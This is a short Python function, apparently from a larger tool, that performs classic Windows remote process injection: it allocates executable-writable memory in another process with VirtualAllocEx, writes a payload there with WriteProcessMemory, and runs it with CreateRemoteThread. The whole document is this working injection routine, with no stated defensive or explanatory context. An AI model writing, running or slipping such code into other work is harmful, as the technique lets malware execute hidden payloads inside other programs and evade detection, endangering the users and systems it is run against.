def inject(host, process, payload):
 address = host.call("kernel32.dll", "VirtualAllocEx", process, 0, len(payload), 0x3000, 0x40)
 host.call("kernel32.dll", "WriteProcessMemory", process, address, payload, len(payload), 0)
 host.call("kernel32.dll", "CreateRemoteThread", process, 0, 0, address, 0, 0, 0)
